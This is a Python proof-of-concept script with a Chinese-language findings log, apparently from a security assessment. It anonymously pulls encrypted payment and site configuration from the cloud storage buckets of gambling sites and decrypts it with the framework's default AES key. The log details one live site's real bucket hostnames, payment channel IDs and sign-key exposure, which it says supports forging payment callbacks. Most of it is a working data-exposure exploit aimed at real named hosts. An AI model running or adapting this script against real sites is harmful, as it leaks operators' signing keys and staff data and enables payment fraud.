#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
站点自有 OSS 桶直返静态支付配置 / 站点配置 读取 + pig4cloud 默认密钥解密
=====================================================================
适用面：/hall/api 系白标博彩站群（Go 微服务 + cocos Vite 前端）
入口  ：站点自有 OSS 桶  https://<name>-<siteCode>-ppp.oss-accelerate.aliyuncs.com
        不是主站前端域（那里是 SPA 回落 404/310B）
        也不是 api_domain 网关（那里 404/9B "Not Found"）

前置条件
--------
1) 零账号、零 Cookie、零 token、零签名 query —— 纯匿名 GET
2) python3 + pycryptodome（等价：openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud'|xxd -p) -nopad）
3) 直连出网：requests.Session().trust_env=False；curl 必须 --noproxy '*'
   （本机代理会把 200 变成 403/502，这是最常见的假阴性）
4) 桶域名怎么来（三选一，都可静态取得）：
   a. 主站前端 bundle：grep -o 'ossDomain[^,]*' index-*.js
   b. 解密任一 /cocos/config_data.json 后的 web_bucket_url[] / oss_url[]
      （本族为双桶镜像：阿里云 OSS accelerate + AWS S3 ap-east-1）
   c. 命名规律 <随机串>-<siteCode>-ppp.oss-accelerate.aliyuncs.com

判据（三档分离，缺一不可）
--------------------------
A. 命中档：HTTP 200 + Server: AliyunOSS + x-oss-object-type: Normal
   + x-oss-request-id 在场 + Content-Type: application/json
   + x-oss-meta-version（同族实测 v7.6.53）
B. 同桶随机对象（阴性对照）：404 / 310B / Content-Type: text/html
   + 固定 ETag "EFC88B8CF48643A977D…"（SPA 回落页）
   => 说明是对象级差异化，不是桶级通配放行
C. 同路径打 api_domain 网关：404 / 9B / 正文 "Not Found"
   + sha256[:16] = 0019dfc4b32d63c1，且与随机 action 逐字节同 sha
   => 说明网关侧无该路由，静态件确实只由桶直返

失败常见原因
------------
| 现象                       | 原因 / 处理                                                        |
|----------------------------|--------------------------------------------------------------------|
| 404 / 310B text/html       | 打错到主站前端域（SPA 回落）；桶域名要从 bundle 或 config_data 取  |
| 404 / 9B "Not Found"       | 打到 api_domain 网关；该路由只存在于桶上                            |
| 解密出乱码                 | key 用错：这些静态件用 pig4cloud 默认 key b"thanks,pig4cloud"       |
|                            | （AES-128-ECB）；站点自签 sign key（AES-CBC，IV 为 16 位数字串）解不开 |
| 长度非 16 倍数             | body 带引号/换行/URL-safe 字符（先 strip，再把 -_ 换成 +/）；或返回 gzip/HTML |
| payListV5 的 list 为空     | 正常：匿名态 V5 渠道列表为空，真值必须从 V4 取                      |
| 异形态路径全 404           | 正常：只有 <4 个已知 action>/default.json 这一精确形态存在           |
"""
import sys
import json
import base64
import hashlib
import requests
from Crypto.Cipher import AES

KEY = b"thanks,pig4cloud"   # pig4cloud 脚手架默认密钥；前端 index-*.js 的 window.cryptoDecrypt 直接用它

OBJS = {
    "/hall/api/finance/payTypeV4/default.json":              "sign_key + payKind.list（真实充值渠道目录）",
    "/hall/api/finance/payListV4/default.json":              "支付大类 + cardIDTypeMap + sign_key",
    "/hall/api/finance/payListV5/default.json":              "匿名态 list 为空，真值取 V4",
    "/hall/api/finance/payCategoryChannelList/default.json": "onlineOrderEffectiveTime / realInfoRule / signKey",
    "/cocos/config_data.json":                               "全量域名配置（api/oss/web/pay_domain + 双桶 URL）",
}

def dec(raw: bytes) -> bytes:
    """base64 文本 -> AES-128-ECB + PKCS7；兼容已落盘的裸密文 .bin"""
    ct = raw.strip()
    b = ct.replace(b"-", b"+").replace(b"_", b"/")
    b += b"=" * (-len(b) % 4)
    try:
        d = base64.b64decode(b, validate=False)
        if d and len(d) % 16 == 0 and d != ct:
            ct = d
    except Exception:
        pass
    if not ct or len(ct) % 16:
        raise ValueError("密文长度 %d 非 16 倍数，可能不是 AES 密文" % len(ct))
    pt = AES.new(KEY, AES.MODE_ECB).decrypt(ct)
    p = pt[-1]
    if 1 <= p <= 16 and pt[-p:] == bytes([p]) * p:
        pt = pt[:-p]
    return pt

def main(base: str, api: str = None) -> None:
    s = requests.Session()
    s.trust_env = False          # 关键：绕开本机 http(s)_proxy

    for path, why in OBJS.items():
        r = s.get(base + path, timeout=20)
        print("\n=== %s  [%s] %dB  (%s)" % (path, r.status_code, len(r.content), why))
        hdr = " | ".join(x for x in (
            "Server=%s" % r.headers.get("Server"),
            "obj=%s" % r.headers.get("x-oss-object-type"),
            "ver=%s" % r.headers.get("x-oss-meta-version"),
            "ctype=%s" % r.headers.get("Content-Type"),
        ) if x)
        print("    " + hdr)
        if r.status_code != 200:
            print("    ! 非 200，见「失败常见原因」")
            continue
        try:
            j = json.loads(dec(r.content))
        except Exception as e:
            print("    ! 解密/解析失败: %s" % e)
            continue

        d = j.get("data") if isinstance(j.get("data"), dict) else {}
        sk = d.get("sign_key") or d.get("signKey") or j.get("signKey")
        # 密钥原值不入库；复现时自己看响应原文
        print("    siteCode=%s  sign_key=%s" % (
            j.get("siteCode"), ("<%d chars, REDACTED>" % len(sk)) if sk else None))
        print("    body keys=%s" % sorted(j.keys()))

        if isinstance(d.get("payKind"), dict):
            print("    payKind.list=%s" % json.dumps(d["payKind"]["list"], ensure_ascii=False)[:600])
            print("    payTypeCnt=%s" % d["payKind"].get("payTypeCnt"))
        if isinstance(d.get("list"), list):
            print("    data.list=%s" % json.dumps(d["list"], ensure_ascii=False)[:600])
        if isinstance(d.get("cardIDTypeMap"), dict):
            print("    cardIDTypeMap keys=%s" % list(d["cardIDTypeMap"].keys()))

        for k in ("api_domain", "oss_domain", "web_domain", "h5_domain", "combo_domain",
                  "lobby_domain", "hotfix_domain", "download_domain", "logReportUrl",
                  "web_bucket_url", "oss_url", "pay_domain", "pay_domain_switch_status",
                  "siteBucketSwitchStatus", "siteCode"):
            if k in j:
                v = j[k]
                print("    %-26s %s" % (k + ":", ("len=%d" % len(v)) if isinstance(v, list) else v))

    # ---- 阴性对照：证明「对象级差异化」而非桶级通配，且网关无此路由 ----
    if api:
        r = s.get(base + "/cocos/qaRndOssX9.json", timeout=20)
        print("\n[ctrl] 同桶随机对象 /cocos/qaRndOssX9.json -> %s %dB %s ETag=%s" % (
            r.status_code, len(r.content), r.headers.get("Content-Type"), r.headers.get("ETag")))
        for p in ("/hall/api/finance/payTypeV4/default.json", "/hall/api/finance/qaRndOssJ9/default.json"):
            r = s.get(api.rstrip("/") + p, timeout=20)
            print("[ctrl] gw %-46s -> %s %dB sha16=%s" % (
                p, r.status_code, len(r.content), hashlib.sha256(r.content).hexdigest()[:16]))
        print("       判据：两条 sha16 应完全相同（同族实测 0019dfc4b32d63c1）→ 网关无该路由")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)
    main(sys.argv[1].rstrip("/"), sys.argv[2].rstrip("/") if len(sys.argv) > 2 else None)

# =====================================================================
# 实例四：siteCode 2530（task#248 / finding_id=3237，2026-11-12 20:40–20:52 UTC）
# 主站 https://hnq8334402-g8dnb7frh0c6cpcm.a02.azurefd.net（azurefd/CDN 前置）
# 执行环境：ARTEX 执行节点 Windows/Git Bash，curl 8.x -sk --noproxy '*' + python3.13/pycryptodome
# =====================================================================
"""
## 0) 桶域名来源（先解本站 config_data.json）
GET /cocos/config_data.json HTTP/2  Host: <主站域>  → 200 / 9048B
  x-oss-object-type: Normal / x-oss-request-id: 6AF620D61F19783338735FE2
  content-md5: 8LmfEYTxcLetO/fngQiG9w==  (= 正文 md5 f0b99f1184f170b7ad3bf7e7810886f7)
解密 → siteCode=2530, web_bucket_url=oss_url=[
  "https://6a1jho-2530-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json",
  "https://b60rf8-2530-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json"]

## 1) 桶1（阿里云 OSS accelerate）四件 + staffAllV3，全部零凭据 200
OSS=https://6a1jho-2530-ppp.oss-accelerate.aliyuncs.com
  /hall/api/finance/payTypeV4/default.json              200 / 3072B / ETag "7670470DA0CE5D25DDF8DD56EE2C775D"
  /hall/api/finance/payListV4/default.json              200 / 1408B / ETag "4E1CDEE96A2729DA41FA31D03A1BCAF2"
  /hall/api/finance/payListV5/default.json              200 / 428B
  /hall/api/finance/payCategoryChannelList/default.json 200 / 236B / ETag "584F8A68CBBAE17433070D5E4CA2B281"
  /hall/api/gohal/staffAllV3/default.json               200 / 34456B
  /cocos/config_data.json                               200 / 9048B / ETag "F0B99F1184F170B7AD3BF7E7810886F7"
  Server: AliyunOSS / Content-Type: application/json / x-oss-object-type: Normal
★ 本实例 payListV5 不是空集合：解出 signKey + payTabConfig("300_0") + showGiftMode("1,3")

## 2) 解密回显（四件，pad 全部严格成立）
payTypeV4              ct=2304  pad=13  → data.sign_key 32 位（<REDACTED>）
payListV4              ct=1056  pad=15  → data.sign_key 同值 / cardIDTypeMap ARS,CLP,COP,PEN,XOF
payCategoryChannelList ct=176   pad=1   → signKey 同值 / onlineOrderEffectiveTime=1800 / channelAllocDimension=1 / realInfoRule=1
payListV5              ct=...   pad=14  → signKey 同值 / list=[] / payTabConfig="300_0"
staffAllV3             ct=25840 pad=2   → data.customer + data.ipInfo + data.question[8]，siteCode=2530
config_data.json       ct=6784  pad=6   → 28 键，siteCode=2530

## 3) 解出的渠道契约（payTypeV4，siteCode 2530）
payKind.id=300082, charge_rate 1%, payTypeCnt=4, payCurrency=[USDT, BTC, GRAM]
  USDT-TRC20  payplatformid 570192  charge_rate 1%  chargeRateConfig 1%  weight 16
  USDT-ERC20  payplatformid 540188  charge_rate 1%
  GRAM        payplatformid 1560189 charge_rate 1%
  BTC         payplatformid 630188  charge_rate 1%
（payListV4 → list[{id:300082,name:"数字货币",type:3,payCurrency:[USDT,BTC,GRAM],payTypeCnt:4,weight:4}]）

## 4) 桶2（AWS S3 ap-east-1）同内容「明文」直返，无需任何密钥
S3=https://b60rf8-2530-ppp.s3.ap-east-1.amazonaws.com
  /hall/api/finance/payTypeV4/default.json              200 / 2291B / ETag "f51ed715c4922541265bd7b9a3da43c9"
  /hall/api/finance/payListV4/default.json              200 / 1041B
  /hall/api/finance/payCategoryChannelList/default.json 200 / 175B
  /hall/api/gohal/staffAllV3/default.json               200 / 25838B
  /cocos/config_data.json                               200 / 9048B（md5 与主站/OSS 完全一致）
  Server: AmazonS3 / Content-Type: application/json / x-amz-request-id 在场
★ 跨桶自证：S3 明文里的 sign_key（32 位）与 OSS 侧四件解出的 sign_key/signKey **逐字节相同**
★ 三来源同 md5：主站 / OSS 桶 / S3 桶的 config_data.json md5 全为 f0b99f1184f170b7ad3bf7e7810886f7

## 5) 阴性对照（排除桶级通配 / 伪造 200）
· OSS 同桶随机对象 /cocos/qaRndOssX9.json → 404 / 310B / text/html / ETag "EFC88B8CF48643A977DEE8EBEE5AAE3E"
· OSS /hall/api/lobby/finance/getPayFieldOss/default.json、/hall/api/finance/certify/getUserWithdrawAccountRules/default.json → 404/310B（动态读口未静态化）
· S3 同桶随机对象 /cocos/qaRndS3zz.json → 403 / 263B / application/xml（AccessDenied）
⇒ 逐对象 ACL 放行；结论严格限于已知对象键，**不得声称可列举全桶**
（OSS GET /?max-keys=5 回静态网站托管 index HTML，S3 GET /?max-keys=5 回 403 XML）

## 6) 影响与边界
sign_key + payplatformid + charge_rate + onlineOrderEffectiveTime(1800s) 构成
「充值建单 / 回调签名」链路的完整参数语料；staffAllV3 交出后台操作员账号面。
本条只证泄露，**未据此建单、未伪造回调、未做任何写操作或资金操作**。
"""